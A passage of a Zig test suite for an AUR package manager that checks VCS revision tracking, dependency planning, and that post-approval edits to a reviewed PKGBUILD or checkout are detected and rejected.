    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try seedNeededInstalledPackage(allocator, io, paths.root, "demo-git", "1-1");
    try createAurFixtureRepository(allocator, io, paths.remote_root, "demo-git", null);
    const remote = try endpoints.gitRemoteUrl(allocator, paths.remote_root, "demo-git");
    defer allocator.free(remote);
    const source = try std.fmt.allocPrint(allocator, "git+file://{s}", .{remote});
    defer allocator.free(source);
    var rev = try builder.run(allocator, io, &.{ "git", "rev-parse", "HEAD" }, remote, null);
    defer rev.deinit(allocator);
    const head = try allocator.dupe(u8, std.mem.trim(u8, rev.stdout, " \t\r\n"));
    defer allocator.free(head);
    const old_sha = "0000000000000000000000000000000000000000";

    // Seed the store at the old revision, as a previous build left it.
    {
        var seeder = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer seeder.deinit();
        try setFixtureVcsSha(seeder, "demo-git", source, old_sha);
    }

    // The checker loads the stale snapshot before the upgrade persists.
    var checker = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    checker.alpm.disable_transaction_hooks();
    var context = operation_api.OperationContext.init(allocator, io);
    defer context.deinit();
    context.setQuestionHandler(.{ .function = struct {
        fn accept(_: ?*anyopaque, _: operation_api.Question) operation_api.QuestionResponse {
            return .accepted;
        }
    }.accept });
    checker.setOperationContext(&context);
    var service = rpc.TestService{ .packages = &.{.{ .Name = "demo-git", .PackageBase = "demo-git" }} };
    service.install(&checker.aur_client);

    // The upgrade records the new revision while the checker is still alive.
    {
        var upgrader = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer upgrader.deinit();
        try setFixtureVcsSha(upgrader, "demo-git", source, head);
    }

    const updates = try checker.getPackagesNeedingUpdate(true);
    defer {
        for (updates) |*update| update.deinit(allocator);
        allocator.free(updates);
    }
    try std.testing.expect(!checker.vcs_store_dirty);
    checker.setOperationContext(null);
    checker.deinit();

    const stored = try readFixtureVcsSha(allocator, io, paths.root, "demo-git");
    defer allocator.free(stored);
    try std.testing.expectEqualStrings(head, stored);
}

test "AUR merge save preserves concurrent changes to untouched packages" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    const old_one = "1111111111111111111111111111111111111111";
    const old_two = "2222222222222222222222222222222222222222";
    const new_one = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const new_two = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
    {
        var seeder = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer seeder.deinit();
        try setFixtureVcsSha(seeder, "one-git", "git+file:///tmp/one", old_one);
        try setFixtureVcsSha(seeder, "two-git", "git+file:///tmp/two", old_two);
    }
    var first = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer first.deinit();
    var second = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer second.deinit();
    try setFixtureVcsSha(first, "one-git", "git+file:///tmp/one", new_one);
    try setFixtureVcsSha(second, "two-git", "git+file:///tmp/two", new_two);

    const stored_one = try readFixtureVcsSha(allocator, io, paths.root, "one-git");
    defer allocator.free(stored_one);
    const stored_two = try readFixtureVcsSha(allocator, io, paths.root, "two-git");
    defer allocator.free(stored_two);
    try std.testing.expectEqualStrings(new_one, stored_one);
    try std.testing.expectEqualStrings(new_two, stored_two);
}

test "AUR pinned VCS install records the built commit rather than HEAD" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "pinned-git", null);
    const remote = try endpoints.gitRemoteUrl(allocator, paths.remote_root, "pinned-git");
    defer allocator.free(remote);
    var rev = try builder.run(allocator, io, &.{ "git", "rev-parse", "HEAD" }, remote, null);
    defer rev.deinit(allocator);
    const head = try allocator.dupe(u8, std.mem.trim(u8, rev.stdout, " \t\r\n"));
    defer allocator.free(head);
    const built = "cccccccccccccccccccccccccccccccccccccccc";

    const checkout = try std.fs.path.join(allocator, &.{ paths.cache_root, "pinned-git" });
    defer allocator.free(checkout);
    try std.Io.Dir.cwd().createDirPath(io, checkout);
    const pkgbuild_path = try std.fs.path.join(allocator, &.{ checkout, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    const pkgbuild = try std.fmt.allocPrint(
        allocator,
        "pkgname=pinned-git\npkgver=1\npkgrel=1\narch=('any')\nsource=('git+file://{s}')\npackage() {{ :; }}\n",
        .{remote},
    );
    defer allocator.free(pkgbuild);
    try writeFixtureFile(io, pkgbuild_path, pkgbuild, false);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("pinned-git", "pinned-git");
    try manager.updateVcsStoreForPackageCommit("pinned-git", built);

    try std.testing.expectEqualStrings(built, manager.vcs_store.get("pinned-git")[0].commit_sha);
    const stored = try readFixtureVcsSha(allocator, io, paths.root, "pinned-git");
    defer allocator.free(stored);
    try std.testing.expectEqualStrings(built, stored);
    try std.testing.expect(!std.mem.eql(u8, stored, head));
}

test "AUR manager that never modified the VCS store does not rewrite it on deinit" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    const sha = "dddddddddddddddddddddddddddddddddddddddd";
    {
        var seeder = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer seeder.deinit();
        try setFixtureVcsSha(seeder, "quiet-git", "git+file:///tmp/quiet", sha);
    }
    const path = try fixtureVcsStorePath(allocator, paths.root);
    defer allocator.free(path);
    const before = try std.Io.Dir.cwd().readFileAlloc(io, path, allocator, .limited(65536));
    defer allocator.free(before);
    {
        var reader = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        try std.testing.expect(!reader.vcs_store_dirty);
        reader.deinit();
    }
    const after = try std.Io.Dir.cwd().readFileAlloc(io, path, allocator, .limited(65536));
    defer allocator.free(after);
    try std.testing.expectEqualStrings(before, after);
}

test "AUR VCS metadata derivation failure surfaces a best-effort warning" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    const checkout = try std.fs.path.join(allocator, &.{ paths.cache_root, "warn-git" });
    defer allocator.free(checkout);
    try std.Io.Dir.cwd().createDirPath(io, checkout);
    const pkgbuild_path = try std.fs.path.join(allocator, &.{ checkout, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    // A -git named package whose PKGBUILD exposes no derivable VCS source.
    try writeFixtureFile(io, pkgbuild_path, "pkgname=warn-git\npkgver=1\npkgrel=1\narch=('any')\npackage() { :; }\n", false);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("warn-git", "warn-git");
    const Capture = struct {
        warnings: usize = 0,
        fn info(data: ?*anyopaque, args: events.InformationalArgs) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            if (std.mem.indexOf(u8, args.message, "VCS version metadata could not be updated") != null) self.warnings += 1;
        }
    };
    var capture: Capture = .{};
    _ = try manager.dispatcher.addInformationalHandler(.{ .function = Capture.info, .data = &capture });

    try manager.updateVcsStoreForPackage("warn-git", "");
    try std.testing.expectEqual(@as(usize, 1), capture.warnings);
    try std.testing.expectEqual(@as(usize, 0), manager.vcs_store.get("warn-git").len);
}

test "AUR dependency lookup misses allow fallback and matching split outputs without failure events" {
    const Capture = struct {
        failures: usize = 0,

        fn event(data: ?*anyopaque, value: operation_api.Event) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            if (value == .failure) self.failures += 1;
        }
    };
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    var context = operation_api.OperationContext.init(allocator, io);
    defer context.deinit();
    var capture: Capture = .{};
    const subscription = try context.subscribe(.{ .function = Capture.event, .data = &capture });
    defer _ = context.unsubscribe(subscription);
    manager.setOperationContext(&context);
    defer manager.setOperationContext(null);

    var info = try (pkgbuild_parser.PkgbuildParser{ .allocator = allocator, .io = io }).parser_content(
        \\pkgname=shelly-flatpak-backend-git
        \\pkgver=3.1.4
        \\pkgrel=1
        \\arch=('any')
        \\depends=('shelly-git=3.1.4-1')
    , null);
    defer info.deinit(allocator);
    var fallback = try dependency_resolver.resolve(allocator, &info, false, manager.dependencyBackend());
    defer fallback.deinit(allocator);
    try std.testing.expectEqual(@as(usize, 0), fallback.repo_packages.len);
    try std.testing.expectEqual(@as(usize, 1), fallback.aur_packages.len);
    try std.testing.expectEqualStrings("shelly-git", fallback.aur_packages[0].dependency.name);
    try std.testing.expectEqualStrings("3.1.4-1", fallback.aur_packages[0].dependency.version);

    var split = try dependency_resolver.resolveWithProvided(allocator, &info, false, manager.dependencyBackend(), &.{.{
        .name = "shelly-git",
        .version = "3.1.4-1",
    }});
    defer split.deinit(allocator);
    try std.testing.expectEqual(@as(usize, 0), split.repo_packages.len);
    try std.testing.expectEqual(@as(usize, 0), split.aur_packages.len);
    try std.testing.expectEqual(@as(usize, 0), capture.failures);
}

test "AUR dependency planning uses sandbox-evaluated conditional arrays" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);

    try createAurFixtureRepository(allocator, io, paths.remote_root, "dynamic-deps", null);
    const remote = try std.fs.path.join(allocator, &.{ paths.remote_root, "dynamic-deps.git" });
    defer allocator.free(remote);
    const pkgbuild_path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    try writeFixtureFile(
        io,
        pkgbuild_path,
        "pkgname=dynamic-deps\npkgver=1\npkgrel=1\narch=('any')\n" ++
            "_enable_plasmoid=${SYNCTHING_TRAY_ENABLE_PLASMOID:-1}\n" ++
            "makedepends=('cmake')\n" ++
            "[[ $_enable_plasmoid ]] && makedepends+=('libplasma' 'extra-cmake-modules')\n" ++
            "prepare() { exit 42; }\npkgver() { printf 2; }\npackage() { :; }\n",
        false,
    );
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "conditional dependencies" }, remote);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("dynamic-deps", "dynamic-deps");
    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer });

    var prepared = try manager.preparePackageForBuild("dynamic-deps", null);
    defer prepared.deinit(allocator);
    try manager.requirePkgbuildApproval(&prepared);
    const initial_digest = prepared.digest;
    try manager.resolvePreparedDependencies(&prepared, &.{"dynamic-deps"});
    try manager.verifyPreparedPackage(&prepared);
    try std.testing.expectEqualSlices(u8, &initial_digest, &prepared.digest);
    try std.testing.expectEqualStrings("1", prepared.info.pkg_version.?);
    const metadata = prepared.dependency_metadata.?;
    try std.testing.expectEqual(@as(usize, 3), metadata.parsed_make_depends.len);
    try std.testing.expectEqualStrings("cmake", metadata.parsed_make_depends[0].name);
    try std.testing.expectEqualStrings("libplasma", metadata.parsed_make_depends[1].name);
    try std.testing.expectEqualStrings("extra-cmake-modules", metadata.parsed_make_depends[2].name);
}

// Exercise the metadata subprocess protocol without requiring root/runuser in
// tests. Production always uses invokingUserCleanCommand at this boundary.
fn runFixtureSrcinfoCommand(manager: *Manager, command: []const u8, prepared: *const PreparedPackage, digest: package_builder.pkgbuild_review.Digest, purpose: Manager.SrcinfoPurpose) ![]u8 {
    const encoded = std.fmt.bytesToHex(digest, .lower);
    var arguments: std.ArrayList([]const u8) = .empty;
    defer arguments.deinit(manager.allocator);
    try arguments.appendSlice(manager.allocator, &.{ command, "build", "--makesrcinfo", "--review-digest", &encoded, prepared.pkgbuild_path });
    if (purpose == .dependencies) try arguments.append(manager.allocator, "--metadata-only");
    var result = try builder.runWithEnvironment(manager.allocator, manager.io(), manager.environ, arguments.items, prepared.cache_path, 120);
    defer result.deinit(manager.allocator);
    return manager.readSrcinfoCommandResult(prepared.package_name, &result);
}

test "AUR dependency planning preserves approval before explicit pkgver refresh" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    for ([_]bool{ false, true }) |external| {
        var paths = try createAurManagerFixturePaths(allocator, io);
        defer paths.deinit(allocator);
        try createAurFixtureRepository(allocator, io, paths.remote_root, "demo-git", null);
        const remote = try std.fs.path.join(allocator, &.{ paths.remote_root, "demo-git.git" });
        defer allocator.free(remote);
        const path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
        defer allocator.free(path);
        const original = "pkgbase=demo-git\npkgname=('demo-git' 'demo-docs')\npkgver=1\npkgrel=7\narch=('any')\n" ++
            "pkgver() { printf '2\\n'; }\npackage_demo-git() { :; }\npackage_demo-docs() { depends=(\"demo-git=$pkgver-$pkgrel\"); }\n";
        try writeFixtureFile(io, path, original, false);
        try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, remote);
        try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "dynamic version" }, remote);
        var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer manager.deinit();
        _ = try manager.cachePkgbase("demo-git", "demo-git");
        const Approval = struct {
            calls: usize = 0,
            fn answer(data: ?*anyopaque, _: PkgbuildDiffRequest) bool {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                self.calls += 1;
                return true;
            }
        };
        var approval: Approval = .{};
        manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer, .data = &approval });
        var prepared = try manager.preparePackageForBuild("demo-git", null);
        defer prepared.deinit(allocator);
        try manager.requirePkgbuildApproval(&prepared);
        const initial_digest = prepared.digest;
        if (external) {
            const command = try std.fs.path.join(allocator, &.{ paths.root, "metadata-child" });
            errdefer allocator.free(command);
            try writeFixtureFile(
                io,
                command,
                "#!/bin/sh\nset -eu\n" ++
                    "test \"$1\" = build && test \"$2\" = --makesrcinfo && test \"$3\" = --review-digest\n" ++
                    "if [ \"${6:-}\" = --metadata-only ]; then\n" ++
                    "  printf 'pkgbase = demo-git\\n\\tpkgver = 1\\n\\tpkgrel = 7\\n\\tarch = any\\n\\npkgname = demo-git\\n\\npkgname = demo-docs\\n\\tdepends = demo-git=1-7\\n'\n" ++
                    "  exit 0\nfi\n" ++
                    "sed -i \"s/^pkgver=1$/pkgver='2'/; s/^pkgrel=7$/pkgrel=1/\" PKGBUILD\n" ++
                    "printf 'pkgbase = demo-git\\n\\tpkgver = 2\\n\\tpkgrel = 1\\n\\tarch = any\\n\\npkgname = demo-git\\n\\npkgname = demo-docs\\n\\tdepends = demo-git=2-1\\n'\n",
                true,
            );
            manager.build_command = command;
        }
        const planned = try manager.generateReviewedSrcinfoUsing(&prepared, .dependencies, runFixtureSrcinfoCommand);
        defer allocator.free(planned);
        try std.testing.expect(std.mem.indexOf(u8, planned, "depends = demo-git=1-7") != null);
        try manager.verifyPreparedPackage(&prepared);
        try std.testing.expectEqualStrings(original, prepared.new_pkgbuild);
        try std.testing.expectEqualSlices(u8, &initial_digest, &prepared.digest);
        try std.testing.expectEqualSlices(u8, &initial_digest, &manager.approved_pkgbuild_reviews.get("demo-git").?.digest);
        const generated = try manager.generateReviewedSrcinfoUsing(&prepared, .refresh_version, runFixtureSrcinfoCommand);
        defer allocator.free(generated);
        try std.testing.expect(std.mem.indexOf(u8, generated, "depends = demo-git=2-1") != null);
        try manager.verifyPreparedPackage(&prepared);
        try manager.requirePkgbuildApproval(&prepared);
        try std.testing.expectEqual(@as(usize, 1), approval.calls);
        try std.testing.expect(!std.mem.eql(u8, &initial_digest, &prepared.digest));
        try std.testing.expectEqualStrings("2", prepared.info.pkg_version.?);
        try std.testing.expectEqualStrings("1", prepared.info.pkg_rel.?);
        const expected = try package_builder.pkgver_update.render(allocator, original, "2");
        defer allocator.free(expected);
        try std.testing.expectEqualStrings(expected, prepared.new_pkgbuild);
        const repeated = try manager.generateReviewedSrcinfoUsing(&prepared, .refresh_version, runFixtureSrcinfoCommand);
        defer allocator.free(repeated);
        try std.testing.expectEqualStrings(generated, repeated);
        try manager.requirePkgbuildApproval(&prepared);
        try std.testing.expectEqual(@as(usize, 1), approval.calls);
        if (manager.build_command) |command| {
            allocator.free(command);
            manager.build_command = null;
        }
        const artifacts = try manager.buildPreparedPackage(&prepared, &.{ "demo-git", "demo-docs" }, false);
        defer package_builder.deinitArtifacts(allocator, artifacts);
        try std.testing.expectEqual(@as(usize, 2), artifacts.len);
    }
}

test "AUR dependency planning installs recursive tools before prepare and stops on decline or cancellation" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    const Outcome = enum { install, decline_plan, cancel_dependency_install };
    for ([_]Outcome{ .install, .decline_plan, .cancel_dependency_install }) |outcome| {
        var paths = try createAurManagerFixturePaths(allocator, io);
        defer paths.deinit(allocator);
        const names = [_][:0]const u8{ "fixture-leaf", "fixture-tool", "fixture-app" };
        for (names, 0..) |name, index| {
            try createAurFixtureRepository(allocator, io, paths.remote_root, name, null);
            const remote = try std.fmt.allocPrint(allocator, "{s}/{s}.git", .{ paths.remote_root, name });
            defer allocator.free(remote);
            const path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
            defer allocator.free(path);
            const dependency = if (index == 0)
                try allocator.dupe(u8, "")
            else
                try std.fmt.allocPrint(allocator, "makedepends=('{s}')\n", .{names[index - 1]});
            defer allocator.free(dependency);
            const check = if (index == 0)
                try allocator.dupe(u8, ":")
            else
                try std.fmt.allocPrint(allocator, "test -f '{s}/alpm-root/usr/share/issue2087/{s}'", .{ paths.root, names[index - 1] });
            defer allocator.free(check);
            const content = try std.fmt.allocPrint(allocator, "pkgname={s}\npkgver=1\npkgrel=7\narch=('any')\n{s}" ++
                "prepare() {{ {s} || return; printf '%s\\n' '{s}' >> '{s}/phases'; }}\n" ++
                "pkgver() {{ printf 2; }}\n" ++
                "package() {{ mkdir -p \"$pkgdir/usr/share/issue2087\"; printf installed > \"$pkgdir/usr/share/issue2087/{s}\"; }}\n", .{ name, dependency, check, name, paths.root, name });
            defer allocator.free(content);
            try writeFixtureFile(io, path, content, false);
            try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, remote);
            try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "prepare requires installed dependency" }, remote);
        }
        var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer manager.deinit();
        manager.alpm.disable_transaction_hooks();
        for (names) |name| {
            _ = try manager.cachePkgbase(name, name);
            try manager.bin_variant_cache.put(try allocator.dupe(u8, name), null);
        }
        var service = rpc.TestService{ .packages = &.{
            .{ .Name = "fixture-leaf", .PackageBase = "fixture-leaf" },
            .{ .Name = "fixture-tool", .PackageBase = "fixture-tool" },
            .{ .Name = "fixture-app", .PackageBase = "fixture-app" },
        } };
        service.install(&manager.aur_client);
        var context = operation_api.OperationContext.init(allocator, io);
        defer context.deinit();
        const Answers = struct {
            outcome: Outcome,
            context: *operation_api.OperationContext,
            plan_confirmations: usize = 0,
            dependency_cancellations: usize = 0,

            fn answer(data: ?*anyopaque, question: operation_api.Question) operation_api.QuestionResponse {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (question.envelope.backend == .aur and question.kind == .confirm_transaction) {
                    self.plan_confirmations += 1;
                    if (self.outcome == .decline_plan) return .declined;
                }
                return .accepted;
            }

            fn info(data: ?*anyopaque, args: events.InformationalArgs) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (self.outcome != .cancel_dependency_install or args.event_type != .aur_install_start) return;
                if (!std.mem.eql(u8, args.package_name orelse return, "fixture-leaf")) return;
                // libalpm installs local archives without another confirmation.
                // Cancel at the shared install boundary to cover both backends.
                self.dependency_cancellations += 1;
                self.context.cancel();
            }
        };
        var answers = Answers{ .outcome = outcome, .context = &context };
        context.setQuestionHandler(.{ .function = Answers.answer, .data = &answers });
        _ = try manager.dispatcher.addInformationalHandler(.{ .function = Answers.info, .data = &answers });
        manager.setOperationContext(&context);
        defer manager.setOperationContext(null);
        if (outcome != .install) {
            // Neither declining the plan nor cancelling the leaf's install may
            // install packages or allow dependents to enter prepare().
            try std.testing.expectError(error.Cancelled, manager.installPackages(&.{"fixture-app"}));
            for (names) |name| try std.testing.expect(!manager.alpm.is_package_installed(name));
        } else {
            try manager.installPackages(&.{"fixture-app"});
            var installed = (try manager.alpm.get_single_installed_package("fixture-app")).?;
            defer installed.deinit(allocator);
            try std.testing.expectEqualStrings("2-1", installed.version().?);
        }
        try std.testing.expectEqual(@as(usize, 1), answers.plan_confirmations);
        try std.testing.expectEqual(@as(usize, if (outcome == .cancel_dependency_install) 1 else 0), answers.dependency_cancellations);
        if (outcome == .decline_plan) {
            try std.testing.expectError(error.FileNotFound, paths.temporary.dir.access(io, "phases", .{}));
            continue;
        }
        const phases = try paths.temporary.dir.readFileAlloc(io, "phases", allocator, .unlimited);
        defer allocator.free(phases);
        try std.testing.expectEqualStrings(
            if (outcome == .cancel_dependency_install) "fixture-leaf\n" else "fixture-leaf\nfixture-tool\nfixture-app\n",
            phases,
        );
    }
}

test "AUR dependency planning rejects metadata child edits including pkgver" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    const cases = [_]struct { edit: []const u8, expected: anyerror }{
        .{ .edit = "sed -i 's/^pkgver=1$/pkgver=2/' PKGBUILD", .expected = error.ReviewedPkgbuildChanged },
        .{ .edit = "printf '\\n# changed\\n' >> PKGBUILD", .expected = error.ReviewedPkgbuildChanged },
        .{ .edit = "git -c user.name=Tests -c user.email=tests@example.invalid -c commit.gpgsign=false commit --allow-empty -m changed", .expected = error.ReviewedCheckoutChanged },
        .{ .edit = "exit 37", .expected = error.BuildFailed },
    };
    for (cases) |case| {
        var paths = try createAurManagerFixturePaths(allocator, io);
        defer paths.deinit(allocator);
        try createAurFixtureRepository(allocator, io, paths.remote_root, "demo", null);
        var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer manager.deinit();
        _ = try manager.cachePkgbase("demo", "demo");
        manager.setPkgbuildApprovalHandler(.{ .function = struct {
            fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
                return true;
            }
        }.answer });
        var prepared = try manager.preparePackageForBuild("demo", null);
        defer prepared.deinit(allocator);
        try manager.requirePkgbuildApproval(&prepared);
        const original_digest = prepared.digest;
        const command = try std.fs.path.join(allocator, &.{ paths.root, "metadata-child" });
        manager.build_command = command;
        const script = try std.fmt.allocPrint(allocator, "#!/bin/sh\nset -eu\ntest \"$6\" = --metadata-only\n{s}\n" ++
            "printf 'pkgbase = demo\\n\\tpkgver = 1\\n\\tpkgrel = 1\\n\\tarch = any\\n\\npkgname = demo\\n'\n", .{case.edit});
        defer allocator.free(script);
        try writeFixtureFile(io, command, script, true);
        try std.testing.expectError(case.expected, manager.generateReviewedSrcinfoUsing(&prepared, .dependencies, runFixtureSrcinfoCommand));
        try std.testing.expectEqualStrings("1", prepared.info.pkg_version.?);
        try std.testing.expectEqualSlices(u8, &original_digest, &prepared.digest);
        try std.testing.expectEqualSlices(u8, &original_digest, &manager.approved_pkgbuild_reviews.get("demo").?.digest);
        try std.testing.expect(prepared.dependency_metadata == null);
    }
}

test "AUR explicit pkgver refresh rejects unrelated edits and preserves the original approval" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    const cases = [_]struct {
        edit: []const u8,
        change_version: bool = true,
        versioned_source: bool = false,
        expected: anyerror = error.ReviewedPkgbuildChanged,
    }{
        .{ .edit = "printf '\\n# unrelated edit\\n' >> PKGBUILD" },
        .{ .edit = "printf changed > helper-1" },
        .{ .edit = "printf changed > helper-1", .change_version = false },
        .{ .edit = "chmod 755 helper-1" },
        .{ .edit = "printf changed > demo.install" },
        .{ .edit = "printf changed > docs.changelog" },
        .{ .edit = ":", .versioned_source = true },
        .{ .edit = "git -c user.name=Tests -c user.email=tests@example.invalid -c commit.gpgsign=false commit --allow-empty -m changed", .expected = error.ReviewedCheckoutChanged },
        .{ .edit = "exit 37", .expected = error.BuildFailed },
    };
    for (cases) |case| {
        var paths = try createAurManagerFixturePaths(allocator, io);
        defer paths.deinit(allocator);
        try createAurFixtureRepository(allocator, io, paths.remote_root, "demo-git", null);
        const remote = try std.fs.path.join(allocator, &.{ paths.remote_root, "demo-git.git" });
        defer allocator.free(remote);
        const path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
        defer allocator.free(path);
        const original = try std.fmt.allocPrint(
            allocator,
            "pkgbase=demo-git\npkgname=('demo-git' 'demo-docs')\npkgver=1\npkgrel=7\narch=('any')\n" ++
                "source=(\"{s}\")\nsha256sums=('SKIP')\ninstall=demo.install\n" ++
                "pkgver() {{ printf '2\\n'; }}\npackage_demo-git() {{ :; }}\npackage_demo-docs() {{ changelog=docs.changelog; }}\n",
            .{if (case.versioned_source) "helper-${pkgver}" else "helper-1"},
        );
        defer allocator.free(original);
        try writeFixtureFile(io, path, original, false);
        for ([_][]const u8{ "helper-1", "helper-2", "demo.install", "docs.changelog" }) |name| {
            const file = try std.fs.path.join(allocator, &.{ remote, name });
            defer allocator.free(file);
            try writeFixtureFile(io, file, "# reviewed\n", false);
        }
        try runFixtureCommand(allocator, io, &.{ "git", "add", "." }, remote);
        try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "reviewed inputs" }, remote);
        var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer manager.deinit();
        _ = try manager.cachePkgbase("demo-git", "demo-git");
        manager.setPkgbuildApprovalHandler(.{ .function = struct {
            fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
                return true;
            }
        }.answer });
        var prepared = try manager.preparePackageForBuild("demo-git", null);
        defer prepared.deinit(allocator);
        try manager.requirePkgbuildApproval(&prepared);
        const original_digest = prepared.digest;
        const command = try std.fs.path.join(allocator, &.{ paths.root, "metadata-child" });
        manager.build_command = command;
        const script = try std.fmt.allocPrint(
            allocator,
            "#!/bin/sh\nset -eu\n{s}\n{s}\nprintf 'pkgbase = demo-git\\n\\tpkgver = 2\\n\\tpkgrel = 1\\n\\tarch = any\\n\\npkgname = demo-git\\n'\n",
            .{
                if (case.change_version) "sed -i \"s/^pkgver=1$/pkgver='2'/; s/^pkgrel=7$/pkgrel=1/\" PKGBUILD" else ":",
                case.edit,
            },
        );
        defer allocator.free(script);
        try writeFixtureFile(io, command, script, true);
        try std.testing.expectError(case.expected, manager.generateReviewedSrcinfoUsing(&prepared, .refresh_version, runFixtureSrcinfoCommand));
        try std.testing.expectEqualStrings(original, prepared.new_pkgbuild);
        try std.testing.expectEqualStrings("1", prepared.info.pkg_version.?);
        try std.testing.expectEqualSlices(u8, &original_digest, &prepared.digest);
        try std.testing.expectEqualSlices(u8, &original_digest, &manager.approved_pkgbuild_reviews.get("demo-git").?.digest);
    }
}

test "AUR pkgver planning reports the failing batch package and underlying review error" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    for ([_]bool{ false, true }) |upgrade| {
        var paths = try createAurManagerFixturePaths(allocator, io);
        defer paths.deinit(allocator);
        for ([_][]const u8{ "first", "second" }) |name|
            try createAurFixtureRepository(allocator, io, paths.remote_root, name, null);
        var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
        defer manager.deinit();
        manager.alpm.disable_transaction_hooks();
        var service = rpc.TestService{ .packages = &.{
            .{ .Name = "first", .PackageBase = "first" },
            .{ .Name = "second", .PackageBase = "second" },
        } };
        service.install(&manager.aur_client);
        var context = operation_api.OperationContext.init(allocator, io);
        defer context.deinit();
        manager.setOperationContext(&context);
        defer manager.setOperationContext(null);
        const path = try std.fs.path.join(allocator, &.{ paths.cache_root, "second", "PKGBUILD" });
        defer allocator.free(path);
        const Capture = struct {
            path: []const u8,
            failures: usize = 0,
            named_status: bool = false,
            batch_subject: bool = false,
            fn answer(_: ?*anyopaque, _: operation_api.Question) operation_api.QuestionResponse {
                return .accepted;
            }
            fn info(data: ?*anyopaque, args: events.InformationalArgs) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (args.event_type == .aur_build_start and std.mem.eql(u8, args.package_name orelse "", "second"))
                    writeFixtureFile(std.testing.io, self.path, "pkgname=second\npkgver=999\npkgrel=1\narch=('any')\npackage() { :; }\n", false) catch unreachable;
            }
            fn event(data: ?*anyopaque, value: operation_api.Event) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                switch (value) {
                    .started => |started| if (started.envelope.parent_id == null and started.envelope.backend == .aur) {
                        self.batch_subject = started.envelope.subject == null;
                    },
                    .failure => |failure| {
                        self.failures += 1;
                        std.testing.expectEqual(error.ReviewedCheckoutChanged, failure.err) catch unreachable;
                        std.testing.expectEqualStrings("second", failure.envelope.subject.?) catch unreachable;
                        std.testing.expectEqualStrings(buildFailureReason(error.ReviewedCheckoutChanged), failure.message) catch unreachable;
                    },
                    .status => |status| if (std.mem.eql(u8, status.code orelse "", "aur_package_failed")) {
                        self.named_status = std.mem.eql(u8, status.package_name orelse "", "second");
                    },
                    else => {},
                }
            }
        };
        var capture: Capture = .{ .path = path };
        context.setQuestionHandler(.{ .function = Capture.answer });
        _ = try context.subscribe(.{ .function = Capture.event, .data = &capture });
        _ = try manager.dispatcher.addInformationalHandler(.{ .function = Capture.info, .data = &capture });
        const result = if (upgrade) manager.updatePackages(&.{ "first", "second" }) else manager.installPackages(&.{ "first", "second" });
